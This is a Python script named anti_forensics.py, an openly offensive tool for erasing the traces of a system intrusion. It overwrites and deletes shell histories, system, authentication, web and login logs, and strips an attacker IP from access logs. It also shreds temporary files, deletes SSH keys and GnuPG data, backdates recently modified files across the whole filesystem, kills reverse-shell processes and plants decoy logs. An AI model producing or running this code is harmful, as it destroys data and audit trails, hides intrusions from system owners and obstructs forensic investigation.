# anti_forensics.py - Remove all traces of the attack
import os
import sys
import time
import random
import subprocess
import re
import shutil
from datetime import datetime

class AntiForensics:
    def __init__(self):
        self.platform = sys.platform
        self.timestamp = datetime.now().isoformat()
        self.log_files = []
        self.temp_files = []
        
    def run_cleanup(self):
        """Run complete anti-forensics cleanup"""
        print('[AF] Starting anti-forensics cleanup...')
        
        self._wipe_bash_history()
        self._wipe_system_logs()
        self._wipe_web_logs()
        self._wipe_temp_files()
        self._wipe_shell_history()
        self._wipe_processes()
        self._wipe_network_logs()
        self._wipe_application_logs()
        self._corrupt_timestamps()
        self._plant_decoys()
        
        print('[AF] Anti-forensics cleanup complete')
    
    def _wipe_bash_history(self):
        """Wipe bash history"""
        if self.platform == 'win32':
            return
        
        # Clear current history
        os.system('history -c')
        os.system('unset HISTFILE')
        
        # Wipe history file
        history_files = [
            os.path.expanduser('~/.bash_history'),
            os.path.expanduser('~/.zsh_history'),
            os.path.expanduser('~/.fish_history')
        ]
        
        for hist_file in history_files:
            if os.path.exists(hist_file):
                # Overwrite with random data
                with open(hist_file, 'wb') as f:
                    f.write(os.urandom(os.path.getsize(hist_file) * 3))
                os.remove(hist_file)
                print(f'[AF] Wiped {hist_file}')
    
    def _wipe_system_logs(self):
        """Wipe system logs"""
        log_dirs = [
            '/var/log',
            '/var/log/apache2',
            '/var/log/nginx',
            '/var/log/mysql',
            '/var/log/redis',
            '/var/log/syslog',
            '/var/log/auth.log',
            '/var/log/secure',
            '/var/log/messages'
        ]
        
        for log_dir in log_dirs:
            if os.path.exists(log_dir):
                # Overwrite with null bytes
                if os.path.isfile(log_dir):
                    with open(log_dir, 'wb') as f:
                        f.write(os.urandom(1024 * 1024))  # 1MB random data
                    os.remove(log_dir)
                elif os.path.isdir(log_dir):
                    for root, dirs, files in os.walk(log_dir):
                        for file in files:
                            if file.endswith('.log'):
                                file_path = os.path.join(root, file)
                                try:
                                    with open(file_path, 'wb') as f:
                                        f.write(os.urandom(1024))  # 1KB random data
                                    os.remove(file_path)
                                except:
                                    pass
                
                print(f'[AF] Wiped {log_dir}')
    
    def _wipe_web_logs(self):
        """Wipe web server logs"""
        web_logs = [
            '/var/log/apache2/access.log',
            '/var/log/apache2/error.log',
            '/var/log/nginx/access.log',
            '/var/log/nginx/error.log',
            '/var/log/httpd/access_log',
            '/var/log/httpd/error_log',
            '/var/log/lighttpd/access.log',
            '/var/log/lighttpd/error.log'
        ]
        
        for log in web_logs:
            if os.path.exists(log):
                # Remove specific entries (your IP)
                try:
                    subprocess.run(
                        f"sed -i '/{self._get_attacker_ip()}/d' {log}",
                        shell=True,
                        capture_output=True
                    )
                    # Overwrite with zeros
                    with open(log, 'wb') as f:
                        f.write(b'\x00' * os.path.getsize(log))
                    os.remove(log)
                    print(f'[AF] Wiped {log}')
                except:
                    pass
    
    def _wipe_temp_files(self):
        """Wipe temporary files"""
        temp_dirs = [
            '/tmp',
            '/var/tmp',
            '/dev/shm',
            os.path.expanduser('~/.cache')
        ]
        
        if self.platform == 'win32':
            temp_dirs = [
                os.environ.get('TEMP', 'C:\\temp'),
                os.environ.get('TMP', 'C:\\tmp'),
                os.path.expanduser('~\\AppData\\Local\\Temp')
            ]
        
        for temp_dir in temp_dirs:
            if os.path.exists(temp_dir):
                # Delete files older than 1 hour (except system files)
                try:
                    subprocess.run(
                        f"find {temp_dir} -type f -mmin +60 -exec shred -vfz {{}} \\;",
                        shell=True,
                        capture_output=True
                    )
                    subprocess.run(
                        f"find {temp_dir} -type f -mmin +60 -delete",
                        shell=True,
                        capture_output=True
                    )
                    print(f'[AF] Cleaned {temp_dir}')
                except:
                    pass
    
    def _wipe_shell_history(self):
        """Wipe shell history for all users"""
        if self.platform == 'win32':
            # Clear PowerShell history
            try:
                subprocess.run(
                    'Clear-History; Remove-Item (Get-PSReadlineOption).HistorySavePath',
                    shell=True,
                    capture_output=True
                )
            except:
                pass
            return
        
        # Find all .bash_history files
        history_cmd = "find /home -name '.bash_history' -exec shred -vfz {} \\;"
        subprocess.run(history_cmd, shell=True, capture_output=True)
        
        # Also wipe root history
        if os.path.exists('/root/.bash_history'):
            subprocess.run('shred -vfz /root/.bash_history', shell=True)
    
    def _wipe_processes(self):
        """Kill malicious processes"""
        malicious_patterns = [
            'nc.*-e',
            'bash.*-i',
            'python.*socket',
            'perl.*reverse',
            'php.*shell',
            'websocket',
            'dns.*tunnel'
        ]
        
        for pattern in malicious_patterns:
            try:
                subprocess.run(
                    f"pkill -f '{pattern}'",
                    shell=True,
                    capture_output=True
                )
                print(f'[AF] Killed processes matching: {pattern}')
            except:
                pass
    
    def _wipe_network_logs(self):
        """Wipe network-related logs"""
        network_logs = [
            '/var/log/lastlog',
            '/var/log/wtmp',
            '/var/log/btmp',
            '/var/log/utmp',
            '/var/log/faillog'
        ]
        
        for log in network_logs:
            if os.path.exists(log):
                with open(log, 'wb') as f:
                    f.write(b'\x00' * os.path.getsize(log))
                os.remove(log)
                print(f'[AF] Wiped {log}')
    
    def _wipe_application_logs(self):
        """Wipe application-specific logs"""
        app_logs = [
            '~/.ssh/known_hosts',
            '~/.ssh/authorized_keys',
            '~/.ssh/id_rsa',
            '~/.ssh/id_rsa.pub',
            '~/.gnupg',
            '~/.cache',
            '~/.local/share'
        ]
        
        for log in app_logs:
            path = os.path.expanduser(log)
            if os.path.exists(path):
                if os.path.isfile(path):
                    with open(path, 'wb') as f:
                        f.write(os.urandom(1024))
                    os.remove(path)
                elif os.path.isdir(path):
                    shutil.rmtree(path)
                print(f'[AF] Removed {log}')
    
    def _corrupt_timestamps(self):
        """Corrupt file timestamps"""
        if self.platform == 'win32':
            return
        
        # Find recently modified files
        find_cmd = "find / -type f -mmin -10 -exec touch -t 202001011200 {} \\;"
        subprocess.run(find_cmd, shell=True, capture_output=True)
        
        print('[AF] Corrupted file timestamps')
    
    def _plant_decoys(self):
        """Plant decoy files to confuse forensics"""
        decoys = [
            '/tmp/legitimate_backup.log',
            '/var/log/nginx/innocent.txt',
            '/var/log/apache2/innocent.log'
        ]
        
        for decoy in decoys:
            try:
                with open(decoy, 'w') as f:
                    f.write(f'Normal log entry - {datetime.now()}\n')
                    f.write('User agent: Mozilla/5.0\n')
                    f.write('Referrer: https://google.com\n')
                print(f'[AF] Planted decoy: {decoy}')
            except:
                pass
    
    def _get_attacker_ip(self):
        """Get attacker IP from environment or config"""
        # This would be your actual IP
        return os.environ.get('ATTACKER_IP', '10.0.0.1')

# Usage
if __name__ == '__main__':
    af = AntiForensics()
    af.run_cleanup()
